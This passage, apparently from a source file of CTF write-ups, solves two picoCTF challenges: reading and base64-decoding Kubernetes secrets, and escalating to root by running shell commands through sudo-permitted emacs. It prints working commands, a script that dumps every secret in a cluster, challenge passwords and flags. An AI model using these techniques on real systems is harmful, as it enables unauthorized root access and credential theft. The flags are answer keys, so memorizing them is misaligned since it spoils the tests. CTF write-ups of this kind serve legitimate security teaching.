## Step 1: Point \`kubeconfig.yaml\` at the Challenge Cluster

Command used:

\`\`\`sh
sed -i '' 's|https://127.0.0.1:6443|https://green-hill.picoctf.net:64061|' kubeconfig.yaml
\`\`\`

Then verify:

\`\`\`sh
kubectl --kubeconfig=kubeconfig.yaml config view --minify
\`\`\`

Relevant result:

\`\`\`yaml
clusters:
- cluster:
    server: https://green-hill.picoctf.net:64061
\`\`\`

## Step 2: Enumerate Namespaces and Secrets

Because the prompt explicitly says the flag is in the secrets, the fastest route is listing secrets in all namespaces. The challenge also says to ignore TLS, so \`--insecure-skip-tls-verify\` is appropriate.

List namespaces:

\`\`\`sh
kubectl --kubeconfig=kubeconfig.yaml --insecure-skip-tls-verify get namespaces
\`\`\`

Output:

\`\`\`text
NAME              STATUS   AGE
default           Active   ...
kube-node-lease   Active   ...
kube-public       Active   ...
kube-system       Active   ...
picoctf           Active   ...
\`\`\`

The presence of a namespace named \`picoctf\` is already a strong indicator that challenge-specific resources are there.

List secrets in all namespaces:

\`\`\`sh
kubectl --kubeconfig=kubeconfig.yaml --insecure-skip-tls-verify get secrets --all-namespaces
\`\`\`

Output:

\`\`\`text
NAMESPACE     NAME                       TYPE                               DATA   AGE
kube-system   chart-values-traefik       helmcharts.helm.cattle.io/values   1      ...
kube-system   chart-values-traefik-crd   helmcharts.helm.cattle.io/values   0      ...
kube-system   k3s-serving                kubernetes.io/tls                  2      ...
picoctf       ctf-secret                 Opaque                             1      ...
\`\`\`

At this point, \`picoctf/ctf-secret\` is clearly the target. There is no need to inspect system secrets first.

## Step 3: Retrieve the Secret

Command:

\`\`\`sh
kubectl --kubeconfig=kubeconfig.yaml --insecure-skip-tls-verify get secret ctf-secret -n picoctf -o yaml
\`\`\`

Output:

\`\`\`yaml
apiVersion: v1
data:
  flag: cGljb0NURntrczNjcjM3NV80MW43X3M0ZjNfOTZhMWYwNzF9Cg==
kind: Secret
metadata:
  name: ctf-secret
  namespace: picoctf
type: Opaque
\`\`\`

The important field is:

\`\`\`text
flag: cGljb0NURntrczNjcjM3NV80MW43X3M0ZjNfOTZhMWYwNzF9Cg==
\`\`\`

## Step 4: Decode the Secret Data

Kubernetes stores secret values in base64 under \`.data\`, so decoding the \`flag\` value reveals the actual flag.

Direct extraction:

\`\`\`sh
kubectl --kubeconfig=kubeconfig.yaml --insecure-skip-tls-verify \\
  get secret ctf-secret -n picoctf -o jsonpath='{.data.flag}'
\`\`\`

Output:

\`\`\`text
cGljb0NURntrczNjcjM3NV80MW43X3M0ZjNfOTZhMWYwNzF9Cg==
\`\`\`

Decode it:

\`\`\`sh
printf '%s' 'cGljb0NURntrczNjcjM3NV80MW43X3M0ZjNfOTZhMWYwNzF9Cg==' | base64 -d
\`\`\`

Result:

\`\`\`text
picoCTF{ks3cr375_41n7_s4f3_96a1f071}
\`\`\`

## Flag

\`\`\`text
picoCTF{ks3cr375_41n7_s4f3_96a1f071}
\`\`\`

## Why This Worked

This challenge is testing a very common Kubernetes concept:

- Secrets are stored as Kubernetes \`Secret\` objects.
- Their values are commonly found in the \`.data\` field.
- The \`.data\` field is base64-encoded, not encrypted by default.

So once API access is available through the provided kubeconfig, the problem reduces to simple cluster enumeration and decoding.

## Shortest Solve Path

If you want the minimal solve sequence:

\`\`\`sh
sed -i '' 's|https://127.0.0.1:6443|https://green-hill.picoctf.net:64061|' kubeconfig.yaml
kubectl --kubeconfig=kubeconfig.yaml --insecure-skip-tls-verify get secrets -A
kubectl --kubeconfig=kubeconfig.yaml --insecure-skip-tls-verify get secret ctf-secret -n picoctf -o jsonpath='{.data.flag}' | base64 -d
\`\`\`

## Alternative Enumeration Approach

Another valid approach is to dump every secret as JSON and decode every \`data\` field automatically:

\`\`\`sh
kubectl --kubeconfig=kubeconfig.yaml --insecure-skip-tls-verify get secrets --all-namespaces -o json | python3 -c "
import json, sys, base64
data = json.load(sys.stdin)
for item in data['items']:
    ns = item['metadata']['namespace']
    name = item['metadata']['name']
    for k, v in item.get('data', {}).items():
        decoded = base64.b64decode(v).decode('utf-8', errors='replace')
        if 'picoCTF' in decoded:
            print(f'[{ns}/{name}] {k}: {decoded}')
"
\`\`\`

That works well when the secret name is not obvious.

## Takeaway

This challenge is a reminder that:

- Access to a Kubernetes API often means access to sensitive configuration data.
- \`Secret\` objects should not be treated as secure just because they are named "secret".
- Base64 is encoding, not protection.
`
writeupContents["SudoMakeASandwich"] = `# Writeup - SUDO MAKE ME A SANDWICH

## Informations du challenge

- **Nom** : SUDO MAKE ME A SANDWICH
- **Catégorie** : General Skills / Privilege Escalation
- **Points** : 50
- **Auteur** : Darkraicg492

### Énoncé

Le challenge fournit un accès SSH :

\`\`\`bash
ssh -p 51157 ctf-player@green-hill.picoctf.net
\`\`\`

Mot de passe :

\`\`\`text
61ecc684
\`\`\`

L’objectif est de lire le flag.

### Hints

- What is sudo?
- How do you know what permission you have?
- picoCTF{FLAG}

---

## Idée générale

Le nom du challenge donne déjà un indice très fort : **\`sudo\`**.

Dans ce type de challenge, le but est souvent :

1. de se connecter à la machine,
2. d’identifier les permissions de l’utilisateur courant,
3. de voir s’il existe une commande autorisée avec \`sudo\`,
4. d’utiliser cette commande pour lire un fichier protégé ou obtenir un shell privilégié.

Ici, le point important est de vérifier **quelles commandes l’utilisateur \`ctf-player\` a le droit d’exécuter avec \`sudo\`**.

---

## Étape 1 - Connexion SSH

Connexion à l’instance :

\`\`\`bash
ssh -p 51157 ctf-player@green-hill.picoctf.net
\`\`\`

Puis entrer le mot de passe :

\`\`\`text
61ecc684
\`\`\`

On arrive alors sur la machine du challenge avec l’utilisateur \`ctf-player\`.

---

## Étape 2 - Vérifier l’utilisateur courant

Première bonne habitude : vérifier qui on est et dans quels groupes on se trouve.

Commande :

\`\`\`bash
id
\`\`\`

Résultat observé :

\`\`\`text
uid=1000(ctf-player) gid=1000(ctf-player) groups=1000(ctf-player)
\`\`\`

### Analyse

- L’utilisateur courant est bien \`ctf-player\`.
- Il n’y a pas de groupe particulier qui donne un accès spécial évident.

Donc la prochaine étape logique est d’examiner les droits \`sudo\`.

---

## Étape 3 - Énumération des permissions sudo

Commande la plus importante du challenge :

\`\`\`bash
sudo -l
\`\`\`

Résultat :

\`\`\`text
Matching Defaults entries for ctf-player on challenge:
    env_reset, mail_badpass, secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin

User ctf-player may run the following commands on challenge:
    (ALL) NOPASSWD: /bin/emacs
\`\`\`

### Analyse

Cette sortie nous apprend plusieurs choses importantes :

- \`ctf-player\` peut exécuter **\`/bin/emacs\`** avec \`sudo\`.
- Le mot-clé **\`NOPASSWD\`** signifie qu’aucun mot de passe n’est demandé pour cette commande.
- \`(ALL)\` signifie que la commande peut être exécutée en tant que n’importe quel utilisateur, y compris \`root\`.

Autrement dit :

\`\`\`bash
sudo /bin/emacs
\`\`\`

sera exécuté avec les privilèges root.

---

## Étape 4 - Pourquoi Emacs est dangereux dans sudo

Beaucoup d’éditeurs ou d’outils interactifs deviennent dangereux lorsqu’ils sont autorisés dans \`sudo\`.

\`emacs\` n’est pas seulement un éditeur de texte :

- il peut lancer des commandes système,
- il peut ouvrir et lire n’importe quel fichier accessible à l’utilisateur qui l’exécute,
- il peut exécuter du code Lisp,
- il peut servir à obtenir un shell.

Donc, si \`emacs\` tourne en root, on peut l’utiliser pour lire des fichiers protégés.

---

## Étape 5 - Tentative de lecture directe du flag

Souvent, dans les challenges picoCTF, le flag se trouve dans :

- \`/root/flag.txt\`
- \`/home/<user>/flag.txt\`
- ou un autre emplacement similaire.

Une première tentative classique serait de lire \`/root/flag.txt\` via Emacs exécuté avec \`sudo\`.

Commande :

\`\`\`bash
sudo /bin/emacs --batch --eval '(princ (shell-command-to-string "cat /root/flag.txt"))'
\`\`\`

### Explication de la commande

- \`sudo /bin/emacs\` : lance Emacs avec les privilèges root.
- \`--batch\` : exécute Emacs sans interface interactive.
- \`--eval\` : demande à Emacs d’évaluer une expression Lisp.
- \`shell-command-to-string "cat /root/flag.txt"\` : lance la commande shell et récupère sa sortie.
- \`princ\` : affiche cette sortie à l’écran.

### Résultat

\`\`\`text
cat: /root/flag.txt: No such file or directory
\`\`\`

### Analyse

Le flag n’est donc pas dans \`/root/flag.txt\`.

Il faut maintenant localiser le bon fichier.

---

## Étape 6 - Recherche des fichiers contenant "flag"

Puisqu’on peut exécuter des commandes en root via Emacs, on peut rechercher les fichiers dont le nom contient \`flag\`.

Commande :

\`\`\`bash
sudo /bin/emacs --batch --eval '(princ (shell-command-to-string "find / -maxdepth 4 -regex \\".*flag.*\\" 2>/dev/null"))'
\`\`\`

### Résultat observé

\`\`\`text
/home/ctf-player/flag.txt
/proc/sys/kernel/acpi_video_flags
/proc/kpageflags
\`\`\`

### Analyse

Parmi les résultats :

- \`/proc/sys/kernel/acpi_video_flags\` et \`/proc/kpageflags\` sont des fichiers système sans rapport avec le challenge.
- Le fichier intéressant est clairement :

\`\`\`text
/home/ctf-player/flag.txt
\`\`\`

---

## Étape 7 - Vérification de l’accès direct

Avant d’utiliser root, on peut tester si l’utilisateur courant peut lire ce fichier directement.

Commande :

\`\`\`bash
cat /home/ctf-player/flag.txt
\`\`\`

Résultat :

\`\`\`text
cat: /home/ctf-player/flag.txt: Permission denied
\`\`\`

### Analyse

C’est un détail important :

- le fichier est dans le home de \`ctf-player\`,
- mais \`ctf-player\` **n’a pas le droit** de le lire directement.

Le challenge oblige donc à exploiter le droit \`sudo\` sur Emacs pour contourner cette restriction.

---

## Étape 8 - Lecture du flag via Emacs root

Il suffit alors de relire ce fichier, mais cette fois à travers Emacs lancé avec \`sudo\`.

Commande finale :

\`\`\`bash
sudo /bin/emacs --batch --eval '(princ (shell-command-to-string "cat /home/ctf-player/flag.txt"))'
\`\`\`

Résultat :

\`\`\`text
picoCTF{ju57_5ud0_17_4c6f730f}
\`\`\`

---

## Flag

\`\`\`text
picoCTF{ju57_5ud0_17_4c6f730f}
\`\`\`

---

## Résumé rapide de l’exploitation

1. Connexion en SSH avec \`ctf-player\`.
2. Vérification des droits avec \`sudo -l\`.
3. Découverte que \`ctf-player\` peut lancer \`/bin/emacs\` en root sans mot de passe.
4. Utilisation d’Emacs en mode batch pour exécuter une commande shell.
5. Recherche du fichier de flag.
6. Lecture du fichier protégé via Emacs exécuté avec \`sudo\`.

---

## Pourquoi cette méthode fonctionne

Le point faible du challenge est la configuration suivante :

\`\`\`text
(ALL) NOPASSWD: /bin/emacs
\`\`\`

Autoriser un programme aussi puissant qu’Emacs dans \`sudo\` est une mauvaise pratique de sécurité, parce qu’il permet :

- d’exécuter des commandes système,
- de lire des fichiers root,
- de modifier des fichiers sensibles,
- et potentiellement d’obtenir un shell root.

Donc même si on ne nous donne pas directement \`sudo /bin/sh\`, avoir \`sudo /bin/emacs\` revient pratiquement au même en termes d’impact.

---

## Variante possible

Une autre approche aurait été d’ouvrir Emacs avec \`sudo\` de manière interactive, puis d’utiliser ses fonctionnalités pour lancer un shell ou ouvrir directement le fichier.

Par exemple, dans un contexte réel, ce type de binaire est souvent référencé dans GTFOBins.

Mais pour un CTF, la méthode \`--batch --eval\` est meilleure car :

- elle est rapide,
- elle est propre,
- elle ne demande pas d’interaction manuelle,
- elle permet d’automatiser l’exploitation.

---

## Leçon à retenir

Quand un challenge parle de \`sudo\`, les commandes à tester en priorité sont :

\`\`\`bash
id
sudo -l
whoami
pwd
ls -la
\`\`\`

Et quand une commande inhabituelle est autorisée dans \`sudo\` comme :

- \`vim\`
- \`nano\`
- \`less\`
- \`man\`
- \`find\`
- \`python\`
- \`perl\`
- \`awk\`
- \`emacs\`

il faut toujours se demander :

**Est-ce que cette commande peut être détournée pour exécuter du code ou lire des fichiers protégés ?**

Dans ce challenge, la réponse était oui.

---

## Commandes utiles récapitulatives

\`\`\`bash
ssh -p 51157 ctf-player@green-hill.picoctf.net
id
sudo -l
sudo /bin/emacs --batch --eval '(princ (shell-command-to-string "find / -maxdepth 4 -regex \\".*flag.*\\" 2>/dev/null"))'
cat /home/ctf-player/flag.txt
sudo /bin/emacs --batch --eval '(princ (shell-command-to-string "cat /home/ctf-player/flag.txt"))'
\`\`\`

---

## Conclusion

Ce challenge est une introduction simple à l’énumération de privilèges sous Linux.

La difficulté ne vient pas d’un exploit complexe, mais du fait de :

- penser à vérifier \`sudo -l\`,
- reconnaître qu’\`emacs\` est exploitable,
- et utiliser cet accès pour lire un fichier normalement interdit.

Le flag obtenu est :

\`\`\`text
picoCTF{ju57_5ud0_17_4c6f730f}
\`\`\`
`
